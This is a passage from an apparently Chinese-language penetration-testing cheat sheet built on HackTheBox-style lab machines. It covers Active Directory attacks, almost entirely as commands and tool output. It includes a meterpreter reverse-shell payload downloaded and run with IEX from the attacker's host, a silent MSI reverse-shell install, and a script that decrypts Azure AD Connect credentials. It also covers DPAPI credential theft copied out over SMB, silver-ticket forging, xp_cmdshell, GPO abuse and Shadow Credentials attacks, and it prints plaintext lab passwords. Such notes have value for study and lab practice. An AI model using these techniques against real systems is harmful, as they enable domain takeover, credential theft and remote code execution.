[*]     PAC_SERVER_CHECKSUM
[*]     PAC_PRIVSVR_CHECKSUM
[*]     EncTicketPart
[*]     EncASRepPart
[*] Saving ticket in Administrator.ccache

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# export KRB5CCNAME=Administrator.ccache

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-wmiexec -k -no-pass DC01.SOUPEDECODE.LOCAL
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
soupedecode.local\administrator
```

## impacket-secretsdump dump 出了 `ntds.dit`

```dart
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
导出为hashes.txt
awk -F: '$1 !~ /\$/ && $1 != "krbtgt" && $1 != "Guest" {print $1, $4}' hashes.txt | while read user hash; do nxc smb 192.168.56.126 -u "$user" -H "$hash"; done
```

## msi马反弹shell

```bash
使用msiexec /quiet /qn /i shell.msi运行msi马

/quiet = Suppress any messages to the user during installation

/qn = No GUI

/i = Regular (vs. administrative) installation
```

## msf接受meterpreterPS1版

```bash
┌─[sg-dedivip-1]─[10.10.14.84]─[skyarrow@htb-a0eszuovi3]─[~/Desktop/www]
└──╼ [★]$ # 在 Kali 上重新生成 Payload
mkdir -p www
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.84 LPORT=5555 -f psh -o www/met-5555.ps1

# 启动 Web 服务器
cd www
python3 -m http.server 8000
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of psh file: 3238 bytes
Saved as: www/met-5555.ps1
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.3.135 - - [22/Jun/2026 03:28:46] "GET /met-5555.ps1 HTTP/1.1" 200 -

PS C:\users\public> powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.84:8000/met-5555.ps1')"

[msf](Jobs:0 Agents:0) exploit(multi/handler) >> set LPORT 5555
LPORT => 5555
[msf](Jobs:0 Agents:0) exploit(multi/handler) >> set PAYLOAD windows/x64/meterpreter/reverse_tcp
PAYLOAD => windows/x64/meterpreter/reverse_tcp
[msf](Jobs:0 Agents:0) exploit(multi/handler) >> run
[*] Started reverse TCP handler on 10.10.14.84:5555
[*] Sending stage (232006 bytes) to 10.129.3.135
[*] Meterpreter session 3 opened (10.10.14.84:5555 -> 10.129.3.135:49173) at 2026-06-22 03:28:51 -0400
```

## Azure Admins

```powershell
$client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Server=127.0.0.1;Database=ADSync;Integrated Security=True"
$client.Open()
$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT keyset_id, instance_id, entropy FROM mms_server_configuration"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$key_id = $reader.GetInt32(0)
$instance_id = $reader.GetGuid(1)
$entropy = $reader.GetGuid(2)
$reader.Close()

$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$config = $reader.GetString(0)
$crypted = $reader.GetString(1)
$reader.Close()

add-type -path 'C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll'
$km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager
$km.LoadKeySet($entropy, $instance_id, $key_id)
$key = $null
$km.GetActiveCredentialKey([ref]$key)
$key2 = $null
$km.GetKey(1, [ref]$key2)
$decrypted = $null
$key2.DecryptBase64ToString($crypted, [ref]$decrypted)
$domain = select-xml -Content $config -XPath "//parameter[@name='forest-login-domain']" | select @{Name = 'Domain'; Expression = {$_.node.InnerXML}}
$username = select-xml -Content $config -XPath "//parameter[@name='forest-login-user']" | select @{Name = 'Username'; Expression = {$_.node.InnerXML}}
$password = select-xml -Content $decrypted -XPath "//attribute" | select @{Name = 'Password'; Expression = {$_.node.InnerXML}}
Write-Host ("Domain: " + $domain.Domain)
Write-Host ("Username: " + $username.Username)
Write-Host ("Password: " + $password.Password)

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# python -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.4.147 - - [23/Jun/2026 13:49:57] "GET /Azure_AD.ps1 HTTP/1.1" 200 -
*Evil-WinRM* PS C:\Users\mhope\Documents> IEX(new-object net.webclient).downloadstring('http://10.10.14.84/Azure_AD.ps1')
Domain: MEGABANK.LOCAL
Username: administrator
Password: d0m@in4dminyeah!
*Evil-WinRM* PS C:\Users\mhope\Documents> exit
```

## 开启禁用用户

```oxygene
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# bloodyAD -d puppy.htb -u ant.edwards -p Antman2025! --dc-ip 10.129.232.75 remove uac -f LOCKOUT -f ACCOUNTDISABLE adam.silver
[+] ['LOCKOUT', 'ACCOUNTDISABLE'] property flags removed from adam.silver's userAccountControl
```

## **DPAPI 加密（CryptProtectData）**，绑定用户或计算机的 **MasterKey**。

```nix
──(root㉿kaada)-[/home/kali/Desktop/puppy]
└─# impacket-smbserver share ./ -smb2support
*Evil-WinRM* PS C:\users\public> copy "C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9" \\10.10.15.116\share\credential_blob
*Evil-WinRM* PS C:\users\public> copy "C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407" \\10.10.15.116\share\masterkey_blob
```

用用户密码（`ChefSteph2025!`）和`SID`解密用户的`DPAPI`主密钥（`masterkey`）,输出用户的主密钥（解密后的Key）

```dns
┌──(root㉿kaada)-[/home/kali/Desktop/puppy]
└─# impacket-dpapi masterkey -file masterkey_blob -password 'ChefSteph2025!' -sid S-1-5-21-1487982659-1829050783-2281216199-1107
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : 556a2412-1275-4ccf-b721-e6a0b4f90407
Flags       :        0 (0)
Policy      : 4ccf1275 (1288639093)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
```

用第**1**步得到的主密钥解密存储的凭据（`credential_blob`）,输出明文凭据（用户名和密码）

得到`steph.cooper_adm`的密码

```ada
┌──(root㉿kaada)-[/home/kali/Desktop/puppy]
└─# impacket-dpapi credential -file credential_blob -key  0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[CREDENTIAL]
LastWritten : 2025-03-08 15:54:29+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=PUPPY.HTB
Description :
Unknown     :
Username    : steph.cooper_adm
Unknown     : FivethChipOnItsWay2025!

```

## 查找并恢复成员

```maxima
PS C:\> Get-ADObject -filter 'isDeleted -eq $true -and name -ne "Deleted Objects"' -includeDeletedObjects -property objectSid,lastKnownParent
Get-ADObject -filter 'isDeleted -eq $true -and name -ne "Deleted Objects"' -includeDeletedObjects -property objectSid,lastKnownParent

Deleted           : True
DistinguishedName : CN=Todd Wolfe\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=voleur,DC=htb
LastKnownParent   : OU=Second-Line Support Technicians,DC=voleur,DC=htb
Name              : Todd Wolfe
                    DEL:1c6b1deb-c372-4cbb-87b1-15031de169db
ObjectClass       : user
ObjectGUID        : 1c6b1deb-c372-4cbb-87b1-15031de169db
objectSid         : S-1-5-21-3927696377-1337352550-2781715495-1110

PS C:\> Restore-ADObject -Identity 1c6b1deb-c372-4cbb-87b1-15031de169db
```

## 一次经典的白银票据制作过程

```tap
白银票据的条件：
    1.需要域的SID值
    2.域名
    3.需要当前服务账户的SID值以及想伪造的服务账户的SID值
    4.需要服务账户的密码的NTLM的hash
    5.spn服务名称

    域中常见的sid值：
    512 → Domain Admins
    519 → Enterprise Admins
    500 → Administrator
```

拥有账户mssqlsvc/purPLE9795!@

查找域SID值并解码

查看当前域名

```sql
SQL (scott  guest@master)> select DEFAULT_DOMAIN() as mydomain;
mydomain
--------
SIGNED
SQL (scott  guest@master)> select SUSER_SID('SIGNED\IT')

-----------------------------------------------------------
b'0105000000000005150000005b7bb0f398aa2245ad4a1ca451040000'
```

解密脚本

```python
#!/usr/bin/env python3
"""
sid_decode.py

将 Windows 二进制 SID（十六进制）解码为可读格式 S-1-...

用法：
  - 单个十六进制字符串：
      ./sid_decode.py 0105000000000005150000005b7bb0f398aa2245ad4a1ca451040000
  - 多个：
      ./sid_decode.py hex1 hex2
  - 从 stdin 读取：
      echo "0105..." | ./sid_decode.py
      ./sid_decode.py < hexlist.txt
"""

import sys

def clean_hex(s: str) -> str:
    """清理输入：去掉0x前缀、空格、冒号等"""
    s = s.strip().lower()
    if s.startswith("0x"):
        s = s[2:]
    s = s.replace(" ", "").replace("\n", "").replace("\r", "").replace(":", "").replace(",", "")
    return s

def decode_sid_from_hex(hexs: str) -> str:
    """把二进制SID（hex）转为 S-1-... 格式"""
    hx = clean_hex(hexs)
    if len(hx) % 2 != 0:
        raise ValueError("十六进制长度必须为偶数。")
    b = bytes.fromhex(hx)
    if len(b) < 8:
        raise ValueError("数据太短，无法构成有效 SID。")

    rev = b[0]
    subc = b[1]
    ident = int.from_bytes(b[2:8], 'big')
    if len(b) < 8 + 4 * subc:
        raise ValueError("长度不足以容纳所有子授权（sub-authorities）。")

    subs = [str(int.from_bytes(b[8 + 4*i:12 + 4*i], 'little')) for i in range(subc)]
    return f"S-{rev}-{ident}" + "".join("-" + s for s in subs)

def main(argv):
    if len(argv) <= 1:
        data = sys.stdin.read().strip()
        if not data:
            print("用法: sid_decode.py <hex> [hex2 ...]\n或通过 stdin 管道输入十六进制字符串。", file=sys.stderr)
            sys.exit(2)
        parts = data.split()
    else:
        parts = argv[1:]

    for p in parts:
        try:
            sid = decode_sid_from_hex(p)
            print(f"INPUT : {p}\nOUTPUT: {sid}\n")
        except Exception as e:
            print(f"INPUT : {p}\nERROR : {e}\n")

if __name__ == "__main__":
    main(sys.argv)
```

查看当前服务账户sid

```1c
SQL (scott  guest@master)> select SUSER_SID('SIGNED\mssqlsvc')

-----------------------------------------------------------
b'0105000000000005150000005b7bb0f398aa2245ad4a1ca44f040000'
```

mssqlsvc的ntlm哈希

```1c
iconv -f ASCII -t UTF-16LE <(printf 'purPLE9795!@') | openssl dgst -md4

ef699384c3285c54128a3ee1ddb1a0cc
```

制作白银票据

```angelscript
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-ticketer -nthash ef699384c3285c54128a3ee1ddb1a0cc -domain-sid S-1-5-21-4088429403-1159899800-2753317549 -domain signed.htb -spn MSSQLSvc/DC01.signed.htb:1433 -groups 1105 -user-id 500 Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for signed.htb/Administrator
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Signing/Encrypting final ticket
[*] 	PAC_SERVER_CHECKSUM
[*] 	PAC_PRIVSVR_CHECKSUM
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Saving ticket in Administrator.ccache

-groups 1105 \  # IT用户的RID（将其加入对应组）
  -user-id 500 \  # 伪造的用户RID（Administrator是500）
  Administrator  # 伪造的用户名
```

```pgsql
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-mssqlclient -k -no-pass dc01.signed.htb
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (SIGNED\Administrator  dbo@master)>
```

开启xp_cmdshell

```pgsql
SQL (SIGNED\Administrator  dbo@master)> enable_xp_cmdshell;
INFO(DC01): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(DC01): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (SIGNED\Administrator  dbo@master)> RECONFIGURE;
SQL (SIGNED\Administrator  dbo@master)> xp_cmdshell whoami
output
---------------
signed\mssqlsvc
NULL
```

伪造域管的白银票据

使用mssql读取系统文件依赖于bulk功能，该功能会审核用户的模拟权限，这通常需要再系统层面设置。

```prolog
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# impacket-ticketer -nthash ef699384c3285c54128a3ee1ddb1a0cc -domain-sid S-1-5-21-4088429403-1159899800-2753317549 -domain signed.htb -spn MSSQLSvc/DC01.signed.htb -groups 512,519,1105 -user-id 1103 Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for signed.htb/Administrator
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Signing/Encrypting final ticket
[*] 	PAC_SERVER_CHECKSUM
[*] 	PAC_PRIVSVR_CHECKSUM
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Saving ticket in Administrator.ccache

 -spn MSSQLSvc/DC01.SIGNED.HTB \  # 注意：这里没有端口号
  -groups 512,519,1105 \  # 512=Domain Admins, 519=Enterprise Admins，1105是ID的RID，这些都可以通过netexec mssql 10.129.242.173 -u scott -p 'Sm230#C5NatH' --local-auth --rid-brute得到
  -user-id 1103 \  # mssqlsvc的RID
  mssqlsvc  # 用户名
```

```pgsql
SQL (SIGNED\mssqlsvc  dbo@master)> sp_configure 'show advanced options', 1
INFO(DC01): Line 196: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (SIGNED\mssqlsvc  dbo@master)> sp_configure 'Ad Hoc Distributed Queries',1;
INFO(DC01): Line 196: Configuration option 'Ad Hoc Distributed Queries' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (SIGNED\mssqlsvc  dbo@master)> RECONFIGURE
SQL (SIGNED\mssqlsvc  dbo@master)> SELECT * FROM OPENROWSET(BULK N'C:\Users\Administrator\desktop\root.txt', SINGLE_CLOB) AS Contents
BulkColumn
---------------------------------------
b'c7a1f6193eb8be48234c25ed998af777\r\n'
SQL (SIGNED\mssqlsvc  dbo@master)>
```

## 查询用户sid

```apache
PS C:\users\mssqlsvc\desktop> Get-WmiObject win32_useraccount

AccountType : 512
Caption     : SIGNED\Administrator
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-500
FullName    :
Name        : Administrator

AccountType : 512
Caption     : SIGNED\Guest
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-501
FullName    :
Name        : Guest

AccountType : 512
Caption     : SIGNED\krbtgt
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-502
FullName    :
Name        : krbtgt

AccountType : 512
Caption     : SIGNED\mssqlsvc
Domain      : SIGNED
SID         : S-1-5-21-4088429403-1159899800-2753317549-1103
FullName    : mssqlsvc
Name        : mssqlsvc
```

## 利用GPO策略将自身添加进管理员组

```vim
PS C:\Users\M.SchoolBus> wget 10.10.15.116/SharpGPOAbuse.exe -O SharpGPOAbuse.exe
PS C:\Users\M.SchoolBus> wget 10.10.15.116/RunasCs.exe -O RunasCs.exe
# 创建一个叫做cat的GPO，链接到指定OU。
PS C:\Users\M.SchoolBus> New-GPO -Name "cat" | New-GPLink -Target "OU=DOMAIN CONTROLLERS,DC=FRIZZ,DC=HTB" -LinkEnabled Yes

GpoId       : 8e89d40a-9979-47d0-8813-aaeea0c43789
DisplayName : cat
Enabled     : True
Enforced    : False
Target      : OU=Domain Controllers,DC=frizz,DC=htb
Order       : 2

# GPO任务为将M.SchoolBus添加到本地管理员组
PS C:\Users\M.SchoolBus> .\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount M.SchoolBus --GPOName "cat" --force
[+] Domain = frizz.htb
[+] Domain Controller = frizzdc.frizz.htb
[+] Distinguished Name = CN=Policies,CN=System,DC=frizz,DC=htb
[+] SID Value of M.SchoolBus = S-1-5-21-2386970044-1145388522-2932701813-1106
[+] GUID of "cat" is: {8E89D40A-9979-47D0-8813-AAEEA0C43789}
[+] Creating file \\frizz.htb\SysVol\frizz.htb\Policies\{8E89D40A-9979-47D0-8813-AAEEA0C43789}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
[+] versionNumber attribute changed successfully
[+] The version number in GPT.ini was increased successfully.
[+] The GPO was modified to include a new local admin. Wait for the GPO refresh cycle.
[+] Done!
# 立即下发
PS C:\Users\M.SchoolBus> gpupdate /force
Updating policy...

Computer Policy update has completed successfully.
User Policy update has completed successfully.
```

## AddKeyCredentialLink

```awk
PS C:\Users\Public> wget 10.10.15.116/Whisker.exe -o Whisker.exe
wget 10.10.15.116/Whisker.exe -o Whisker.exe
PS C:\Users\Public> ./Whisker.exe list /domain:outdated.htb /target:sflowers /dc:DC.outdated.htb
./Whisker.exe list /domain:outdated.htb /target:sflowers /dc:DC.outdated.htb
[*] Searching for the target account
[*] Target user found: CN=Susan Flowers,CN=Users,DC=outdated,DC=htb
[*] Listing deviced for sflowers:
[*] No entries!
PS C:\Users\Public> ./Whisker.exe add /domain:outdated.htb /target:sflowers /dc:DC.outdated.htb /password:kaada
./Whisker.exe add /domain:outdated.htb /target:sflowers /dc:DC.outdated.htb /password:kaada
[*] No path was provided. The certificate will be printed as a Base64 blob
[*] Searching for the target account
[*] Target user found: CN=Susan Flowers,CN=Users,DC=outdated,DC=htb
[*] Generating certificate
[*] Certificate generated
[*] Generating KeyCredential
[*] KeyCredential generated with DeviceID 8b2c7794-7f69-4339-8ebc-9dee3346e503
[*] Updating the msDS-KeyCredentialLink attribute of the target object
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[*] You can now run Rubeus with the following syntax:

Rubeus.exe asktgt /user:sflowers /certificate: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 /password:"kaada" /domain:outdated.htb /dc:DC.outdated.htb /getcredentials /show
PS C:\Users\Public> wget 10.10.15.116/Rubeus.exe -o Rubeus.exe
wget 10.10.15.116/Rubeus.exe -o Rubeus.exe
PS C:\Users\Public> ./Rubeus.exe asktgt /user:sflowers /certificate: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